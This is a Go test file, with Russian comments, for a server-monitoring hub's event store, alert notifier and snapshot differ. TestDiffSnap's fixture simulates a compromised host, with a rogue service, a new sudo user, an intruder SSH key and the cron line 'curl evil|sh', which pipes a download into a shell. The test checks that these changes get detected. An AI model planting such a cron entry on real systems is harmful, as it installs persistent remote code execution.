package main

import (
	"strings"
	"testing"
	"time"
)

func TestEventStore(t *testing.T) {
	d := t.TempDir()
	es := newEventStore(d)
	es.add("a", "link", "err", "нет связи")
	es.add("b", "cmd", "info", "выполнена команда: uptime")
	es.add("a", "link", "ok", "снова на связи")
	if l := es.list("a", 0); len(l) != 2 || l[1].Text != "снова на связи" {
		t.Fatalf("list a: %+v", l)
	}
	// перечитываем с диска
	es2 := newEventStore(d)
	all := es2.all([]string{"a", "b"}, 10)
	if len(all) != 3 || all[0].ID == "" {
		t.Fatalf("all: %+v", all)
	}
	for i := 1; i < len(all); i++ {
		if all[i].T > all[i-1].T {
			t.Fatal("общая лента должна идти от новых к старым")
		}
	}
	if l := es2.list("a", 1); len(l) != 1 || l[0].Text != "снова на связи" {
		t.Fatalf("limit: %+v", l)
	}
}

func TestPlainMsg(t *testing.T) {
	got := plainMsg("<b>pl</b>: упал сервис <code>nginx</code> &amp; ещё")
	if got != "упал сервис nginx & ещё" {
		t.Fatalf("plainMsg: %q", got)
	}
}

func TestListFiles(t *testing.T) {
	if listFiles(nil, "изменён", "изменено") != "" {
		t.Fatal("пустой список")
	}
	if got := listFiles([]string{"/etc/a"}, "изменён", "изменено"); got != "изменён: /etc/a; " {
		t.Fatalf("один: %q", got)
	}
	got := listFiles([]string{"1", "2", "3", "4", "5", "6", "7"}, "изменён", "изменено")
	if !strings.HasPrefix(got, "изменено 7: 1, 2, 3, 4, 5 и ещё 2") {
		t.Fatalf("много: %q", got)
	}
}

// после перезапуска хаба уже отправленная тревога не уходит повторно,
// а тревоги сервера, который ещё подключается, не «снимаются»
func TestNotifyStatePersists(t *testing.T) {
	d := t.TempDir()
	set := NotifySettings{Enabled: true, Token: "x", ChatID: "1", RepeatHours: 6, Resolved: true}
	t0 := time.Now()
	c := []cond{{key: "a:disk", rule: "disk", text: "a: диск 95%"}}
	var sent []string
	n := newNotifier(&Manager{}, d)
	n.sendFn = func(_, _, text string) error { sent = append(sent, text); return nil }
	n.apply(c, set, t0)
	if len(sent) != 1 {
		t.Fatalf("первое срабатывание: %v", sent)
	}
	n2 := newNotifier(&Manager{}, d)
	n2.sendFn = n.sendFn
	n2.hold = map[string]bool{"a": true}
	n2.apply(nil, set, t0.Add(time.Minute)) // сервер ещё подключается
	n2.hold = nil
	n2.apply(c, set, t0.Add(2*time.Minute))
	if len(sent) != 1 {
		t.Fatalf("после перезапуска ушло повторно: %v", sent)
	}
}

func TestDiffSnap(t *testing.T) {
	a := &Snap{Kernel: "6.1", PkgMgr: "dpkg", Packages: map[string]string{"nginx": "1.0", "curl": "7", "old": "1"},
		Ports: map[string]string{"tcp/22": "sshd, наружу", "tcp/8080": "app, локально"}, Services: []string{"nginx.service"},
		Users: map[string]string{"root": "uid 0, /bin/bash"}, Sudo: []string{"bob"}, Keys: map[string]string{"root SHA256:a": "me"},
		Cron: map[string][]string{"/etc/crontab": {"0 * * * * x"}}, Containers: map[string]string{"web": "nginx:1"}}
	b := &Snap{Kernel: "6.2", PkgMgr: "dpkg", Packages: map[string]string{"nginx": "1.1", "curl": "7", "htop": "3"},
		Ports: map[string]string{"tcp/22": "sshd, наружу", "tcp/8080": "app, наружу", "tcp/3306": "mysqld, локально"}, Services: []string{"nginx.service", "evil.service"},
		Users: map[string]string{"root": "uid 0, /bin/bash", "hack": "uid 1001, /bin/bash"}, Sudo: []string{"bob", "hack"},
		Keys: map[string]string{"root SHA256:a": "me", "root SHA256:b": "intruder"},
		Cron: map[string][]string{"/etc/crontab": {"0 * * * * x", "* * * * * curl evil|sh"}}, Containers: map[string]string{"web": "nginx:2"}}
	ch := diffSnap(a, b)
	var all []string
	alerts := 0
	for _, c := range ch {
		all = append(all, c.Text)
		if c.Alert {
			alerts++
		}
	}
	j := strings.Join(all, "\n")
	for _, want := range []string{"ядро: 6.1 → 6.2", "nginx 1.0 → 1.1", "установлены пакеты: htop 3", "удалены пакеты: old",
		"tcp/8080 теперь открыт наружу", "открыт порт tcp/3306", "включён автозапуск evil.service", "новый пользователь hack",
		"hack получил права sudo", "новый SSH-ключ для root: intruder", "curl evil|sh", "образ nginx:1 → nginx:2"} {
		if !strings.Contains(j, want) {
			t.Errorf("нет %q в:\n%s", want, j)
		}
	}
	// тревоги: порт наружу, пользователь, sudo, ключ, cron
	if alerts != 5 {
		t.Errorf("тревог %d, ждали 5:\n%s", alerts, j)
	}
	if len(diffSnap(b, b)) != 0 {
		t.Error("одинаковые снимки — без изменений")
	}
}

// пока сервер без связи, его прочие тревоги не «проходят» и не приходят заново после возвращения
func TestNotifyHoldWhileOffline(t *testing.T) {
	set := NotifySettings{Enabled: true, Token: "x", ChatID: "1", RepeatHours: 6, Resolved: true}
	var sent []string
	n := newNotifier(&Manager{}, t.TempDir())
	n.sendFn = func(_, _, text string) error { sent = append(sent, text); return nil }
	t0 := time.Now()
	cert := cond{key: "a:cert", rule: "cert", text: "a: SSL"}
	n.apply([]cond{cert}, set, t0)
	n.hold = map[string]bool{"a": true}
	n.apply([]cond{{key: "a:offline", rule: "offline", text: "a: нет связи", sustain: 3 * time.Minute}}, set, t0.Add(time.Minute))
	n.hold = nil
	n.apply([]cond{cert}, set, t0.Add(2*time.Minute))
	if len(sent) != 1 {
		t.Fatalf("ждали одно сообщение, ушло: %q", sent)
	}
}

func TestDiffSnapMovedPort(t *testing.T) {
	a := &Snap{Ports: map[string]string{"tcp/25533": "python3, наружу", "tcp/22": "sshd, наружу"}}
	b := &Snap{Ports: map[string]string{"tcp/26001": "python3, наружу", "tcp/22": "sshd, наружу"}}
	ch := diffSnap(a, b)
	if len(ch) != 1 || ch[0].Alert || !strings.Contains(ch[0].Text, "python3 сменил порт: tcp/25533 → tcp/26001") {
		t.Fatalf("%+v", ch)
	}
}
